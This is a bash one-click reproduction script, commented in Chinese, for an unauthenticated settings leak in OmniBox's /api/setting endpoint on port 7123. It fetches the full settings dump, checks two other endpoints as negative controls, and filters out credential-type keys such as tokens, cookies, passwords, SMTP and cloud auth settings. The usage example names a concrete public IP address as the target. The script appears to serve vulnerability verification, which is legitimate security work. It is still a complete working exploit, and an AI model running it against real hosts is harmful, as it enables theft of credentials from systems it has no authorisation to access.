#!/usr/bin/env bash
# OmniBox :7123  GET /api/setting 未授权全量设置泄露 —— 一键复现
# 用法: bash omnibox_api_setting_unauth_leak.sh <HOST>[:PORT] [OUTDIR]
#   例: bash omnibox_api_setting_unauth_leak.sh 20.24.211.216:7123 ./out
set -u
HOST="${1:?usage: $0 <host[:port]> [outdir]}"
OUT="${2:-./omnibox_setting}"
mkdir -p "$OUT"
BASE="http://${HOST}"

# 0) 前置：目标 :7123 可达；零 Cookie / 零 Authorization
#    执行机有系统代理时必须 --noproxy '*'，否则代理页会污染 200/401 判定
CURL="curl -sS --noproxy * -m 15"

# 1) 主判据
curl -sS --noproxy '*' -m 15 -o "$OUT/api_setting.json" \
     -w 'GET /api/setting -> HTTP %{http_code} %{size_download}B\n' \
     "$BASE/api/setting"

# 2) 阴性对照：同前缀其它接口应 401，否则无法排除"整站放行"
curl -sS --noproxy '*' -m 15 -o "$OUT/api_site.json" \
     -w 'GET /api/site    -> HTTP %{http_code} %{size_download}B\n' \
     "$BASE/api/site"
curl -sS --noproxy '*' -m 15 -o "$OUT/api_network_proxy.json" \
     -w 'GET /api/network-proxy -> HTTP %{http_code} %{size_download}B\n' \
     "$BASE/api/network-proxy"

# 3) 解析敏感项（无 jq 时用 grep 兜底）
if command -v jq >/dev/null 2>&1; then
  jq -r '.data[] | "\(.key)\t\(.value)"' "$OUT/api_setting.json" > "$OUT/settings.tsv"
  echo '--- 敏感键 ---'
  jq -r '.data[] | select(.key|test("security_settings|cloud_auth|tvbox|catvod|pansou|smtp|proxy|token|cookie|password")) | "\(.key)"' \
     "$OUT/api_setting.json"
else
  grep -o '"key":"[^"]*"' "$OUT/api_setting.json"
fi

# 4) 结论提示
echo '--- 判读 ---'
grep -q '"code":200' "$OUT/api_setting.json" && grep -q 'security_settings\|cloud_auth\|tvbox_token' "$OUT/api_setting.json" \
  && echo '[+] 命中：/api/setting 未授权返回全量设置（含凭据类字段）' \
  || echo '[-] 未命中：检查端口/路径前缀（部分部署挂 / 反代子路径）、是否需 Host 头、是否被 WAF 拦成 403'